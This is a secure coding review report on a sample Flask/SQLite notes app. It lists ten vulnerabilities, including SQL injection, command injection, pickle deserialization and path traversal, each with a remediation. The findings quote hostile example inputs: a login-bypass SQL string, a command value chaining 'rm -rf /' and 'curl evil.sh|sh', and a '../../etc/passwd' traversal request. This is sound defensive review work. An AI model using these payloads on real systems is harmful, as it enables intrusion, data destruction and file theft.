# Secure Coding Review Report

**Application:** NoteVault — sample Flask notes/user-management web app
**Language / Stack:** Python 3.12, Flask, SQLite
**Scope:** `app_vulnerable.py` (single-file app, ~90 LOC)
**Methods used:** Static analysis (Bandit 1.9.x) + manual line-by-line inspection
**Reviewer date:** 2026-07-07

---

## 1. Summary

The review identified **10 distinct vulnerability classes**, spanning injection flaws, broken authentication, insecure deserialization, and misconfiguration. Bandit's static analysis surfaced 7 of the 10 automatically; the remaining 3 (XSS via explicit `|safe`, path traversal, weak cookie/CORS configuration) required manual review, since they depend on business logic and framework-level context that pattern-based scanners don't fully reason about.

| # | Finding | Severity | CWE | Found by |
|---|---|---|---|---|
| 1 | Hardcoded secret key in source | Medium | CWE-798 | Bandit + manual |
| 2 | Weak, unsalted password hashing (MD5) | High | CWE-327 | Bandit |
| 3 | SQL injection (registration & login) | Critical | CWE-89 | Bandit + manual |
| 4 | Insecure session cookie (no HttpOnly/Secure/SameSite) | Medium | CWE-614 | Manual |
| 5 | Stored/reflected XSS via `|safe` filter | High | CWE-79 | Manual |
| 6 | OS command injection (`shell=True`) | Critical | CWE-78 | Bandit |
| 7 | Path traversal on file download | High | CWE-22 | Manual |
| 8 | Insecure deserialization via `pickle` | Critical | CWE-502 | Bandit |
| 9 | Overly permissive CORS (`*` + credentials) | Medium | CWE-942 | Manual |
| 10 | Debug mode + bind-all in run config | High | CWE-489 / CWE-605 | Bandit |

Overall risk rating for the code as submitted: **Critical** — several findings (SQL injection, command injection, insecure deserialization) each independently allow full compromise of the host or database.

---

## 2. Detailed Findings

### Finding 1 — Hardcoded secret key
**Location:** `app.secret_key = "s3cr3t-key-12345"`
**Risk:** Anyone with source/repo access (including via a leaked git history) can forge session cookies or CSRF tokens signed with this key.
**Remediation:** Load the key from an environment variable or secret manager (Vault, AWS Secrets Manager, etc.) at startup; rotate it if it has ever been committed to version control; fail fast if the variable is unset.

### Finding 2 — Weak password hashing (MD5)
**Location:** `hashlib.md5(password.encode()).hexdigest()`
**Risk:** MD5 is fast and unsalted, making offline brute-force/rainbow-table attacks trivial if the database is ever leaked.
**Remediation:** Use a slow, salted KDF designed for passwords — `werkzeug.security.generate_password_hash` (PBKDF2), or `bcrypt`/`argon2`. Verify with the matching `check_password_hash`/`checkpw`, which also gives constant-time comparison.

### Finding 3 — SQL injection
**Location:** `register()` and `login()`, both build queries via `%` / f-string interpolation.
**Risk:** An attacker can log in without credentials (`' OR '1'='1`) or exfiltrate/modify the entire database.
**Remediation:** Always use parameterized queries (`conn.execute("...WHERE username = ?", (username,))`). Never interpolate user input into SQL strings, including via `%`, `.format()`, or f-strings.

### Finding 4 — Insecure session cookie
**Location:** `resp.set_cookie("user_id", str(user[0]))`
**Risk:** Without `HttpOnly`, JavaScript (e.g., injected via the XSS in Finding 5) can read the cookie and hijack the session. Without `Secure`, it can be sent over plain HTTP and intercepted. Without `SameSite`, it's exposed to CSRF.
**Remediation:** Prefer Flask's built-in signed `session` object over a raw identity cookie. If a cookie is used directly, set `httponly=True, secure=True, samesite="Lax"` (or `"Strict"`).

### Finding 5 — Cross-site scripting (XSS)
**Location:** `render_template_string` with `{{ title|safe }}` / `{{ body|safe }}`.
**Risk:** Jinja2 auto-escapes by default; explicitly marking user-controlled content `|safe` disables that protection, so a note containing `<script>...</script>` executes in every viewer's browser — enabling session theft, defacement, or further attacks.
**Remediation:** Remove `|safe` for any value that originates from user input. If rich formatting is genuinely required, sanitize with an allowlist-based library (e.g., `bleach`) before rendering, rather than trusting raw HTML.

### Finding 6 — OS command injection
**Location:** `subprocess.run("ping -c 1 " + host, shell=True, ...)`
**Risk:** `host` is fully attacker-controlled; a value like `127.0.0.1; rm -rf /` or `` `curl evil.sh|sh` `` executes arbitrary shell commands on the server.
**Remediation:** Never build shell strings from user input. Pass arguments as a list with `shell=False` (the default), and validate `host` against a strict format (a real IP address or an allowlist) before use.

### Finding 7 — Path traversal
**Location:** `open(os.path.join("uploads", filename))` where `filename` comes directly from the query string.
**Risk:** A request like `/download?file=../../etc/passwd` walks out of the intended directory and reads arbitrary files readable by the server process.
**Remediation:** Sanitize the filename with `werkzeug.utils.secure_filename`, resolve the absolute path, and verify it still starts with the intended base directory before opening it. Reject the request otherwise.

### Finding 8 — Insecure deserialization
**Location:** `pickle.loads(data)` on request-supplied bytes.
**Risk:** `pickle` can execute arbitrary code during deserialization. Any client able to POST to `/import` can achieve remote code execution.
**Remediation:** Never unpickle untrusted input. Use a data format with no executable semantics, like JSON, and validate the resulting structure/schema before use.

### Finding 9 — Overly permissive CORS
**Location:** `Access-Control-Allow-Origin: *` combined with `Access-Control-Allow-Credentials: true`.
**Risk:** Browsers actually reject the wildcard-plus-credentials combination, but the intent here (and common variations of this bug that do work) allow any origin to make authenticated cross-origin requests on behalf of a logged-in user, exposing private data to attacker-controlled sites.
**Remediation:** Maintain an explicit allowlist of trusted origins, reflect only a matching origin back in the header, and add `Vary: Origin` so caches don't leak the response to other origins.

### Finding 10 — Debug mode / insecure bind address
**Location:** `app.run(host="0.0.0.0", port=5000, debug=True)`
**Risk:** Flask's debug mode exposes the Werkzeug interactive debugger, which allows arbitrary Python code execution from the browser if an unhandled exception occurs and the debugger PIN is bypassed or leaked. Binding to `0.0.0.0` exposes the service on every network interface, not just localhost.
**Remediation:** Disable debug mode in any environment reachable outside a developer's own machine (gate it behind an environment variable, default `False`). Run behind a production WSGI server (gunicorn/uWSGI) and a reverse proxy, and bind to `127.0.0.1` unless the container/network layer is already isolating exposure.

---

## 3. Tooling Notes

- **Static analyzer:** [Bandit](https://bandit.readthedocs.io/) 1.9.x, run as `bandit -f txt app_vulnerable.py`. It automatically flagged the hardcoded secret, weak hashing, SQL string-building, `shell=True`, `pickle` usage, and debug/bind misconfiguration — 7 of 10 findings, all confirmed as true positives here.
- **Manual review:** Needed to catch the XSS (`|safe` overriding default auto-escaping is a logic/intent issue, not a syntax pattern), path traversal (requires tracing untrusted input to a filesystem sink), and CORS/cookie header configuration (requires understanding the security semantics of specific header combinations).
- **Takeaway:** Static analysis is a fast, high-value first pass but does not replace a manual review focused on business logic, trust boundaries, and framework-specific security defaults.

---

## 4. General Secure Coding Best Practices

1. **Treat all input as untrusted** — query params, form fields, headers, cookies, uploaded files, and even data from your own database if it originated from user input.
2. **Use parameterized queries / ORMs** for all database access; never build SQL via string concatenation or formatting.
3. **Hash passwords with a purpose-built KDF** (argon2id, bcrypt, or PBKDF2 with a high iteration count) — never MD5/SHA1/SHA256 alone.
4. **Rely on your templating engine's auto-escaping**; only bypass it (`|safe`, `mark_safe`, etc.) for content you fully control and have separately sanitized.
5. **Avoid `shell=True` and string-built shell commands.** Use list-form subprocess calls and validate/allowlist any input that reaches an external process.
6. **Never deserialize untrusted data with `pickle`, `marshal`, or `yaml.load` (unsafe mode).** Prefer JSON or a schema-validated format.
7. **Set secure cookie flags** (`HttpOnly`, `Secure`, `SameSite`) and prefer framework-managed sessions over hand-rolled identity cookies.
8. **Keep secrets out of source control** — load them from environment variables or a secrets manager, and rotate anything that has ever been committed.
9. **Configure CORS with an explicit allowlist**, and never combine a wildcard origin with credentialed requests.
10. **Disable debug/verbose error modes in anything internet-reachable**, and bind services to the narrowest network interface that satisfies the deployment.
11. **Run a static analyzer (Bandit, Semgrep, CodeQL) in CI** so these classes of bugs are caught before merge, not in a point-in-time audit.
12. **Pair automated scanning with manual review** for logic-level issues — authorization checks, trust boundaries, and anywhere a security control has been explicitly disabled or bypassed.

---

## 5. Remediation Deliverable

A fully remediated version of the application is provided as `app_secure.py`, implementing the fix described for every finding above. Re-running Bandit against it produces zero medium/high-severity findings (only informational low-severity notices remain, related to the mere presence of the `subprocess` import, which is expected and safe given the surrounding validation).
